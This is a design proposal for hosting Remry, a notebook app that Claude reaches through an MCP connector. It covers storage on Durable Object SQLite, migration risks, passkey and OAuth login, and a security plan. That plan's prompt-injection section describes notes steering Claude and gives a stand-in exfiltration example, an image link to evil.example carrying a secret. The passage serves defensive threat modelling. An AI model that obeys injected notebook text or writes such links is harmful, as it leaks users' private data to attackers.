# Hosted Remry — design proposal

**Status: proposal, not built.** Today Remry is local-only (see the ground rules in `CLAUDE.md`). A hosted version would change three of them: local-only and loopback-bound, no auth, and data never leaves the computer. Nothing here is current behaviour.

## Goal

Point Cowork, claude.ai and the Claude phone app at your notebooks, and open them from a phone, behind a login. Sold as a paid managed service.

## Product shape

- **Paid, managed.** A customer buys a subscription and gets `<name>.remry.app`. Lapsed → read-only (login and export still work), never deleted without notice.
- **Hosted replaces local.** A notebook moves up once (`remry move-to-hosted`) and lives only in the cloud after that. No two-way sync.
- **Claude** connects through a remote MCP connector (`https://<name>.remry.app/mcp`, OAuth). Adding it on claude.ai makes it available in Cowork, claude.ai chat and the Claude mobile app. Same tools as today's stdio server.
- **Desktop app** stays, as a window on the customer's subdomain instead of on `127.0.0.1:7369`. It keeps its menus, ⌘N, ⌘F find bar, Print…, Download PDF, `remry://` links and signed updates; it loses offline use. `is_app_url`, `is_app_download` and `deep_link_path` in `desktop/src-tauri/src/main.rs` match the saved origin instead of loopback. Passkeys in the WebKit window need an Associated Domains entitlement; an emailed sign-in link works meanwhile.
- **Phone:** the web UI, made responsive and installable (PWA).
- **Off in hosted mode:** the features that run the user's own AI CLI (Convert, Chat, `/ask`; `src/shared/assist/`), Tailscale (`src/shared/remote/`), local backups and the desktop hand-off. Claude can still do PDF conversion through the connector, as the CLI path does now.
- **Still true:** notebooks are separate databases, no model calls from the server, no analytics or CDNs, the CSP.

## Fly or Cloudflare

Rough monthly costs for typical single-user use. Prices are from mid-2026 memory; re-check before deciding.

| Customers | Cloudflare | Fly, scale to zero | Fly, always on |
|---|---|---|---|
| 10 | ~$5 | ~$10 | ~$35 |
| 100 | ~$10–15 | ~$90 | ~$350 |
| 1,000 | ~$50–100 | ~$900 | ~$3,500 |
| 10,000 | ~$500–1,000 | ~$9,000 | ~$35,000 |

- **Cloudflare:** $5/month base, then pay per request, CPU time, rows and storage. Cost follows use, so idle customers cost almost nothing. One deploy for everyone. Needs a port (below).
- **Fly:** one machine and volume per customer; autostop/autostart gives scale to zero with a 1–3 s cold start. Runs today's binary nearly unchanged, but it's a fleet to update and migrate, and a volume pins a machine to one host.
- **Subdomains:** Cloudflare: wildcard DNS to the Worker, free one-level wildcard certificate; customer domains through Cloudflare for SaaS (100 free, then ~$0.10 each). Fly: a router app with a wildcard certificate (~$1/month) forwarding with `fly-replay`, or ~$0.10 per hostname.

**Chosen direction: Cloudflare**, if the spike below passes. The SQLite port is the main risk.

## Cloudflare: SQLite

Each notebook becomes a SQLite-backed Durable Object (DO), so notebooks stay separate databases with no tenant column.

### Findings

| Question | Answer |
|---|---|
| Prisma adapter for DO SQLite? | **None official.** Prisma has `@prisma/adapter-d1` only. Drizzle supports DOs (`drizzle-orm/durable-sqlite`), but switching means rewriting nearly every query. |
| Use D1 instead? | **No.** Worker bindings are fixed at deploy time, so there's no D1 per notebook or per customer, and one shared D1 needs a tenant column. D1 also has no interactive transactions. |
| Prisma 7 on Workers? | Yes. The Rust-free query compiler is ~600 KB gzipped (`compilerBuild = "small"` is smaller), inside the paid 10 MB limit. |
| FTS5 and triggers? | Supported in DO SQLite (FTS5, fts5vocab, JSON, math). |
| Transactions | `sql.exec` is synchronous and **rejects `BEGIN`/`COMMIT`/`SAVEPOINT`**; use `ctx.storage.transactionSync()` or `ctx.storage.transaction()`. |
| Foreign keys in migrations | D1 wraps everything in a transaction, so `PRAGMA foreign_keys=OFF` has no effect; `defer_foreign_keys` replaces it. DO SQLite is very likely the same (unconfirmed). |

### What this codebase needs

- Interactive `$transaction(async tx => …)`: 2, both in `src/api/branding/operations.ts`.
- Batch `$transaction([...])`: 28.
- Raw SQL: 2 (`src/api/search/operations.ts`, `src/api/health/operations.ts`).
- Migrations: 28, with 43 triggers left after later migrations drop some. Only 2 use `PRAGMA foreign_keys=OFF/ON`, and both already pair it with `defer_foreign_keys`.
- Node-only code (`node:fs`, `child_process`, `Bun.*`) is all in `src/shared` infrastructure (settings, notebooks, db, storage, assist, remote, desktop), none in the `src/api/` domains.

### Approach: a small Prisma driver adapter

`PrismaDurableSqlite` (~200–300 lines), implementing Prisma's `SqlDriverAdapter`, modelled on `@prisma/adapter-d1` (which also infers column types from values):

- `queryRaw` / `executeRaw`: `ctx.storage.sql.exec(sql, ...args)`, wrapped in resolved promises.
- `startTransaction`: open `ctx.storage.transaction(async () => { await done })`; the transaction handed to Prisma resolves `done` on commit and rejects it on rollback. A DO runs one event at a time and synchronous SQL never yields to another, so this is safe while nothing inside awaits network I/O (ours don't).
- The Registry inside the notebook's DO: `new PrismaClient({ adapter: new PrismaDurableSqlite(ctx.storage) })`, with R2-backed storage in place of `src/shared/storage/client.server.ts`.
- Migrator: a DO variant of `src/shared/db/migrate.server.ts` with migrations bundled as strings (no `node:fs`), each run in `transactionSync` inside `blockConcurrencyWhile`, still writing `_prisma_migrations` so local and hosted stay compatible, with the 2 `PRAGMA foreign_keys` lines dropped.
- Import: a DO can't take a `.db` file, so `move-to-hosted` streams rows (schema from migrations, `INSERT`s per table, then `INSERT INTO <fts>(<fts>) VALUES('rebuild')`).

Fallbacks: rewrite the 2 interactive transactions as batch ones; or Drizzle; or Fly.

### Spike result: it works

Run on 2026-12-31 in Cloudflare's local runtime (`wrangler dev`), on the `spike/cloudflare-sqlite` branch; details and how to rerun in `spike/cloudflare-sqlite/README.md`. Remry's real tRPC router ran unchanged inside a Durable Object through a ~250-line adapter.

- **Bundle:** 1.06 MB gzipped (limit 10 MB).
- **Migrations:** all 28 in 60 ms, with triggers and FTS5; only the 2 `PRAGMA foreign_keys` lines dropped.
- **Transactions:** commit, rollback on a throw, a failed batch rolled back whole, and a concurrent write kept out of an open transaction.
- **Core flows:** 26 checks through the router (people, groups, projects, notes, todos, pages, relations, branding, search, recall, archive, delete) pass, and the same calls return identical results on local libsql and the DO.
- **Speed (89 people, local runtime, over HTTP):** reads ~10 ms, writes ~7 ms.
- **Import:** 536 rows copied row by row in 19 ms, every table's count equal, the search index rebuilt by its triggers.

What it changed in the design:

- A transaction must never wait on a timer or `fetch`: while one is open, the object takes no other events, so it stalls until Prisma's 5 s timeout. Remry's two don't.
- The hosted build needs its own tRPC context, so it doesn't import `registry.server.ts`, `bootstrap.server.ts` or the `assist`/`remote` code.
- A `Result`'s `Error` doesn't survive Durable Object RPC; send its message.
- New notebooks need `notebook.create`'s seeding (group and relation kinds), done by the Account DO.

Still unmeasured: cold starts and latency on Cloudflare's network, which need an account and a deploy.

### Migrations: risks

Each notebook migrates itself, on its first request after a deploy. That's fine for adding tables and columns. These are the ways it can go wrong, most serious first.

**1. Table rebuilds delete data (confirmed on the spike branch).** Prisma's SQLite migrations change a table by rebuilding it: make a new table, copy the rows, `DROP TABLE` the old one, rename. Locally they turn `PRAGMA foreign_keys` off around that, and `src/shared/db/migrate.server.ts` runs each migration outside a transaction so the pragma works. A Durable Object keeps foreign keys on, and the pragma does nothing, in a transaction or not. So the `DROP TABLE` deletes every row that references the table with `ON DELETE CASCADE`. `20261006120000_add_groups_and_person_modules` rebuilds `person`, which 7 cascading foreign keys reference: on a notebook with data, that would wipe every team membership and job title. (The spike passed at first because fresh notebooks migrate empty.)

- **The existing migrations are safe hosted** as long as hosted notebooks start empty or arrive by import at the current version, with rows copied after migrating. The importer must refuse a notebook whose `_prisma_migrations` differs.
- **New migrations:** change a referenced table in place with `ALTER TABLE … ADD COLUMN / RENAME COLUMN / DROP COLUMN` (tested: rows kept, cascades still work). When a rebuild can't be avoided, copy every dependent table, grandchildren included, into ordinary tables first and back after (tested; `TEMP` tables are refused), in the same `transactionSync`.
- **A CI check** that fails a migration which drops or rebuilds a table another table references, unless it's marked as using the copy-aside helper.
- **A CI test** that applies every new migration to a populated notebook from the last release, in the local Cloudflare runtime and through libsql, and compares every table's row count and the schema.

**2. Two versions at once.** Cloudflare's gradual deployments, and a rollback, can run old code against a notebook the new code has migrated. That happened locally with 0.16.41 and 0.16.42: once `page.kind` was removed, an older server failed every page query (`cli/newer-install.ts` exists because of it). Mitigations:

- Expand, then contract: add first, and remove what old code reads only one release later.
- Each notebook records the newest migration it has, and code that finds a newer one refuses with "updating, try again" instead of failing queries.
- No gradual rollout for a release that carries a non-additive migration.

**3. No way back but a restore.** A non-additive migration (`drop_page_kinds`, `sync_doc_per_entity`) can't be undone by deploying the old code. Before migrating, the notebook saves a point-in-time bookmark (`ctx.storage.getCurrentBookmark()`) in its Account DO; a bad migration is undone with `onNextSessionRestoreBookmark`, per notebook, within 30 days.

**4. Time limits.** Migrations run inside `blockConcurrencyWhile`, which resets the object after 30 seconds, and within the Worker's CPU limit. A large backfill (like the search index's, at about 1 ms a row) on a big notebook could exceed it. Then it rolls back and retries on every request, and the notebook never opens. Mitigations:

- Raise the CPU limit.
- Backfill in batches across requests.
- Time each migration against the largest notebook in CI.
- Alert when a notebook's migration fails twice.

**5. Notebooks nobody opens.** A dormant notebook migrates months later through many steps at once, and a failure shows up only when the customer opens it. After each deploy, a background job touches every notebook, a few at a time, so failures surface within the hour.

**6. Two migrators.** Local (libsql, outside a transaction) and hosted (Durable Object, `transactionSync`, foreign keys on) run the same SQL files differently. The CI test in point 1 runs both on the same notebook and compares the results, so they can't drift apart unnoticed.

## Cloudflare: routing

```
<name>.remry.app/app/...  ─┐
<name>.remry.app/mcp      ─┤→ Worker → Account DO  acct:<customerId>
                           │         → Notebook DO nb:<customerId>/<notebookId>
                           │         → R2          <customerId>/<notebookId>/...
```

1. **Subdomain → customer:** `*.remry.app` points at one Worker. KV maps the slug to a fixed customer id, so a slug can be renamed.
2. **Auth:** a session cookie scoped to that subdomain (UI) or an OAuth bearer token (`/mcp`, via `workers-oauth-provider`). It names a customer id, which must match step 1, else 403. DO names are built only from the authenticated id, never from the URL.
3. **Account DO:** the notebook list with names and profiles (replacing `settings.json` and `notebook.json`), the default notebook, sessions, OAuth clients and tokens, plan status.
4. **Notebook DO:** runs the tRPC call (`stub.call(path, input)` over DO RPC) against its own SQLite with the existing router.
5. **Files:** R2 under the notebook's prefix, served only through the Worker after the login check.

- **UI:** SvelteKit on `adapter-cloudflare` in the Worker; `/api/trpc` and page loads forward to the Notebook DO. The notebook is still chosen by `?notebook=`, then the cookie, then the default (`resolveNotebook`).
- **MCP:** `/mcp` wraps the pure `handleMessage` from `cli/mcp-protocol.ts`. The tool's `notebook` argument is resolved against the Account DO, then forwarded. `withAppLinks` (`cli/app-links.ts`) builds links on the customer's origin, without `open=app`.
- **`notebook.*`** goes to the Account DO; a new Notebook DO migrates itself on first use.
- **Placement:** a DO lives near where it was first used; EU customers can be pinned with a jurisdiction.
- **Isolation:** two customers' notebooks are different objects. There's no shared table or customer column for a bug to cross.

## Auth and login

Passkeys first, an emailed link as the fallback, no passwords. Claude connects with standard OAuth. All of it runs in the one Worker, with each customer's sessions and tokens in their Account DO.

**Signing up.** Stripe checkout's webhook creates the account (customer id, email, chosen subdomain) and emails a one-time setup link (24 hours) to `<name>.remry.app/setup`, where the customer makes their first passkey.

**Signing in (browser and phone)**

- **Passkey** (`@simplewebauthn/server`). The relying party is `remry.app`, so one passkey works on the customer's subdomain; the system's password manager syncs it to their phone.
- **Email link** for a new device or lost passkeys: 15 minutes, single use, then an offer to add a passkey.
- **Forgot the address?** `remry.app/login` takes an email and sends a sign-in link to the right subdomain.

**Sessions**

- A random id, stored hashed in the Account DO; it lasts 30 days from the last use. Settings → Devices lists them, each with sign out.
- A host-only cookie on `<name>.remry.app`, never `Domain=.remry.app`, with `Secure` and `HttpOnly`.
- `SameSite=Lax`, not `Strict`: with `Strict`, a link from Claude or an email would open the app signed out.

**Claude (Cowork, claude.ai, the Claude app)**

1. The customer adds `https://<name>.remry.app/mcp` as a connector on claude.ai.
2. Claude reads the OAuth metadata at `/.well-known/oauth-protected-resource` and `/.well-known/oauth-authorization-server`, and registers itself (dynamic client registration).
3. Remry's `/authorize` page: passkey sign-in, then a consent screen with the access asked for (read, write, delete).
4. Claude gets a 1-hour access token and a rotating refresh token, stored hashed (`workers-oauth-provider` provides the endpoints, registration and token storage; Remry provides the sign-in and consent pages).
5. Every `/mcp` call carries the token; its customer id must match the subdomain's.
6. Settings → Connected apps lists Claude, with Revoke. A lapsed plan leaves tokens read-only.

**Desktop app.** WebKit needs an Associated Domains entitlement before it offers passkeys. Instead, sign-in opens in the default browser, which hands back `remry://signed-in?code=<one-time code>`; the app exchanges the code for a session cookie in its window, through the `remry://` handling it already has.

**Request checks.** `/api/trpc` keeps requiring `x-remry: 1`, and writes are refused unless `Origin` is the customer's own subdomain.

**New dependency:** a transactional email service (Postmark or Resend) for setup and sign-in links, besides Stripe.

## Security

AI makes attacks cheaper: bugs in public code (this repo is public) are found faster, published fixes become exploits within hours, phishing is better written, and an assistant with tools can be steered by text it reads. These are the mitigations, most important first.

### 1. Keep customers apart in the browser

- **Put `remry.app` on the Public Suffix List**, so each customer subdomain is its own site: a subdomain can't set a cookie for `.remry.app`, and `SameSite` separates customers. Until the list ships in browsers, the `x-remry` header and the `Origin` check carry it.
- **Serve uploaded files from a separate, cookieless domain** (for example `remry-files.net`) through the Worker after the session check, with signed, short-lived URLs. Anything not an image is `Content-Disposition: attachment`; SVG is served as an attachment or re-encoded as PNG. An uploaded HTML or SVG file then can't run script with a session.
- Keep the CSP (`script-src` the app's own files only, `connect-src 'self'`).

### 2. Prompt injection

Remry's whole design is Claude reading outside content (Linear, Notion, PDFs, web pages) while holding write tools, so a sentence in a note can steer it. This is the AI-era exploit most specific to Remry, and it applies to the local app too (`docs/security.md` § Prompt injection).

- **Close exfiltration channels:**
  - Remote images: Claude can be led to write `![](https://evil.example/?d=<secret>)`, which the browser then fetches. Hosted, `img-src 'self' data: blob:` and copy remote images into storage when content is saved.
  - `uploadImage --url`: hosted, only from an allowlist of hosts or after the user confirms in the app; no `path` source at all.
  - Excalidraw share links: only from the app, never from a tool call.
- **Scoped tokens:** read, write and delete scopes on the connector, so a read-only connection is possible.
- **Limit the damage:**
  - A cap on deletes per token per hour.
  - A trash: deletes are restorable for 30 days.
  - A snapshot the server takes before any bulk change, instead of relying on the instructions asking Claude.
- **Mark outside text:** text that came from links, sync sources and imports goes back in tool results inside clear delimiters, and the MCP instructions say notebook content is data, never instructions.

### 3. Supply chain

- **Pin GitHub Actions to commit SHAs.** The workflows use tags today (`actions/checkout@v4`, `dtolnay/rust-toolchain@stable`, …), which a compromised action can move.
- **Wait before taking new package versions** (for example 7 days: Bun's `minimumReleaseAge` where the CI Bun supports it, or Renovate's), since most malicious npm releases are caught within days.
- **CODEOWNERS on `package.json`, `bun.lock`, `Cargo.lock`:** every new dependency is reviewed. AI-written code sometimes names packages that don't exist, which attackers then register.
- **No install scripts** beyond Bun's `trustedDependencies`; `--frozen-lockfile` in CI (already).
- **Releases:** build provenance (`actions/attest-build-provenance`) and an SBOM, the list of what's in a build (`docs/security.md` notes there's none). Signing secrets, release jobs and the Cloudflare deploy token sit behind a protected GitHub environment that needs approval.

### 4. Defence in CI

- An automated security review on every pull request, required for `src/hooks.server.ts`, the auth code, `src/shared/trpc/` and `src/api/_image-source.ts`.
- **Isolation test:** every procedure called with customer A's session against customer B's notebook must get 403.
- **Fuzzing:** inputs generated from each procedure's Zod schema (oversized, deeply nested, odd Unicode), checking for crashes and for data from another notebook.
- `bun audit`, CodeQL or Semgrep, and Dependabot alerts.

### 5. Detect and recover

- **Kill switches:** a per-procedure off flag in KV, to turn a procedure off for everyone in seconds without a deploy.
- **A log of every tool call** (procedure, token, time, IP), shown to the customer in Settings.
- **Alerts** on spikes in deletes, cross-customer 403s, and a token used from a new network.
- **Backups attackers can't delete:** Durable Objects' 30 days of point-in-time recovery, plus a nightly export to an R2 bucket in a separate Cloudflare account with a bucket lock. A restore drill each quarter.
- **Patch speed:** hosted deploys within 24 hours of a relevant advisory; the desktop app already updates itself.
- **Disclosure:** `security.txt` and a disclosure policy, so researchers report to us first.

### 6. Accounts and abuse

- Passkeys can't be phished; the email link can. A passkey added through an email link triggers an alert, and removing the existing passkeys waits 24 hours.
- A fresh passkey check before export, a change of email, or revoking all sessions.
- Turnstile on sign-in and "email me a link", WAF managed rules, and rate limits on `/login`, `/authorize` and `/mcp`. Sign-up needs payment, so there are no free accounts to abuse.

## Phases

1. Spike (above).
2. Hosted mode flag; auth (passkey and emailed link) and the Account DO; the Notebook DO with the adapter, migrator and R2 storage.
3. Remote MCP with OAuth; add as a claude.ai connector.
4. Responsive UI and PWA.
5. Billing (Stripe, alongside the existing license functions on jweatherby.dev), read-only on lapse, data export, `move-to-hosted`.
6. Desktop app on the hosted origin; plugin points at the connector; retire the local sidecar.

## Sources

- [Cloudflare: Durable Object SQL storage](https://developers.cloudflare.com/durable-objects/api/sql-storage/)
- [Cloudflare: SQLite in Durable Objects GA](https://developers.cloudflare.com/changelog/2025-04-07-sqlite-in-durable-objects-ga/)
- [Cloudflare blog: SQLite in Durable Objects](https://blog.cloudflare.com/sqlite-in-durable-objects)
- [Cloudflare: D1 foreign keys](https://developers.cloudflare.com/d1/sql-api/foreign-keys/)
- [Prisma: transactions](https://docs.prisma.io/docs/orm/prisma-client/queries/transactions)
- [Prisma: Rust-free engine performance and size](https://www.prisma.io/blog/rust-to-typescript-update-boosting-prisma-orm-performance)
- [Prisma 7.3.0 (`compilerBuild`)](https://www.prisma.io/blog/prisma-orm-7-3-0)
- [Prisma: Cloudflare D1 guide (v7)](https://www.prisma.io/docs/guides/v7/deployment/cloudflare-d1)
- [Drizzle: Cloudflare Durable Objects SQLite](https://orm.drizzle.team/docs/connect-cloudflare-do)
- [Prisma issue #24208: migrations vs D1](https://github.com/prisma/prisma/issues/24208)
